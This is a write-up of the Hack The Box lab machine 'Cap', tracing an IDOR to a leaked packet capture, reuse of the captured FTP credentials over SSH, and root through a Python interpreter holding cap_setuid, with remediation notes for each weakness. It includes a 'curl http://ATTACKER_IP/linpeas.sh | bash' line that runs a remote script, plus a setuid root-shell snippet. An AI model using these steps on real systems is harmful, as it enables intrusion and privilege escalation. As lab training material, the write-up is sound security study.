# Hack The Box | Cap

**Difficulty:** Easy  
**OS:** Linux  
**Category:** Web / Privilege Escalation

## Overview

Cap is an Easy Linux machine that demonstrates a complete attack chain starting from a web application vulnerability and ending with local privilege escalation.

The main attack path was:

```text
Web Enumeration
      ↓
IDOR
      ↓
Unauthorized PCAP Download
      ↓
Credential Exposure
      ↓
Credential Reuse
      ↓
SSH Access
      ↓
LinPEAS Enumeration
      ↓
Linux Capability Abuse
      ↓
CAP_SETUID
      ↓
Root
```

> **Lab scope:** Hack The Box Cap challenge environment only. Flags and sensitive values are omitted or redacted where applicable.

---

## 1. Web Enumeration

After enumerating the target, a web application was discovered.

The application exposed a `/data/<id>` endpoint that appeared to reference different resources.

For example:

```text
http://TARGET/data/1
```

Since the resource was identified using a numeric ID controlled by the client, I tested whether changing the ID would allow access to other resources.

The initial request was:

```text
/data/1
```

I then changed the identifier:

```text
/data/2
```

This redirected back to the main page.

I then tested:

```text
/data/0
```

This returned a different resource.

This behavior indicated that the application was not properly enforcing authorization when accessing resources by their ID.

### Finding

**Insecure Direct Object Reference (IDOR)**

The application allowed access to another object by modifying a predictable object identifier.

## 2. IDOR → PCAP File

The resource obtained through the IDOR could be downloaded.

The downloaded file was a packet capture:

```text
.pcap
```

I opened the packet capture in Wireshark to inspect the exposed traffic.

## 3. PCAP Analysis

The packet capture contained FTP traffic.

FTP authentication was visible in plaintext, allowing the username and password to be recovered.

The credentials belonged to:

```text
Username: nathan
Password: <REDACTED>
```

The IDOR exposed authentication material rather than directly granting shell access.

## 4. Credential Reuse → SSH

I first attempted to use the recovered credentials against the FTP service.

The FTP authentication did not work.

Instead of immediately assuming that the credentials were invalid, I considered whether the same credentials might have been reused for another service.

SSH was available on the target, so the credentials were tested there:

```bash
ssh nathan@TARGET
```

The authentication was successful.

This provided an interactive shell as:

```text
nathan
```

The user flag was then obtained.

## 5. Privilege Escalation Enumeration

After obtaining a low-privileged shell, the next objective was to identify possible privilege escalation vectors.

I used **LinPEAS** to automate local enumeration.

On the attacking machine, a temporary HTTP server was started:

```bash
sudo python3 -m http.server 80
```

From the target:

```bash
curl http://ATTACKER_IP/linpeas.sh | bash
```

## 6. Linux Capabilities

LinPEAS reported an interesting configuration:

```text
/usr/bin/python3.8
cap_setuid
cap_net_bind_service
```

`CAP_SETUID` permits changes to process user IDs. Granting this capability to a general-purpose Python interpreter allowed the low-privileged process to change its identity to UID 0.

## 7. Exploiting CAP_SETUID

Python provides access to the operating system's `setuid()` functionality through the `os` module.

The following Python code was used:

```python
import os

os.setuid(0)
os.system("/bin/bash")
```

The resulting shell had root privileges, and the root flag was obtained.

## 8. Vulnerabilities and Weaknesses

### Insecure Direct Object Reference (IDOR)

**Observed evidence:** Changing the numeric resource identifier exposed another downloadable packet capture.

**Root cause:** Object-level access restrictions were not enforced for the exposed resource.

**Impact:** Unauthorized access to sensitive network captures.

**Remediation:** Enforce server-side object authorization for every resource and download request.

### Sensitive Information Disclosure

**Observed evidence:** The packet capture contained plaintext FTP authentication traffic.

**Root cause:** Credentials were transmitted without encryption and exposed in a downloadable artifact.

**Impact:** Recovery of authentication material.

**Remediation:** Use encrypted protocols, restrict access to captures, and sanitize sensitive diagnostic artifacts.

### Credential Reuse

**Observed evidence:** Credentials recovered from FTP traffic authenticated successfully over SSH.

**Root cause:** The same authentication material was accepted across service boundaries.

**Impact:** Initial operating-system access as a low-privileged user.

**Remediation:** Use unique credentials per service, rotate exposed secrets, and prefer managed SSH keys.

### Linux Capability Misconfiguration

**Observed evidence:** Python 3.8 had CAP_SETUID and exploitation resulted in a root shell.

**Root cause:** A general-purpose interpreter was granted unnecessary process identity privileges.

**Impact:** Local privilege escalation to root.

**Remediation:** Remove unnecessary file capabilities, audit privileged executables, and apply least privilege.

## 9. Complete Attack Chain

```text
                    Web Application
                           |
                           v
                      /data/<ID>
                           |
                           v
                         IDOR
                           |
                           v
                  Unauthorized PCAP
                           |
                           v
                    Wireshark
                           |
                           v
              FTP Credential Exposure
                           |
                           v
                 Credential Reuse
                           |
                           v
                       SSH Access
                           |
                           v
                    nathan shell
                           |
                           v
                       LinPEAS
                           |
                           v
               Python CAP_SETUID
                           |
                           v
                    os.setuid(0)
                           |
                           v
                     Root Shell
```

## 10. Key Takeaways

Cap demonstrates how a web access-control failure can expose authentication material that crosses a separate service boundary. The combination of credential reuse and excessive Linux capabilities converted a limited disclosure into full system compromise.
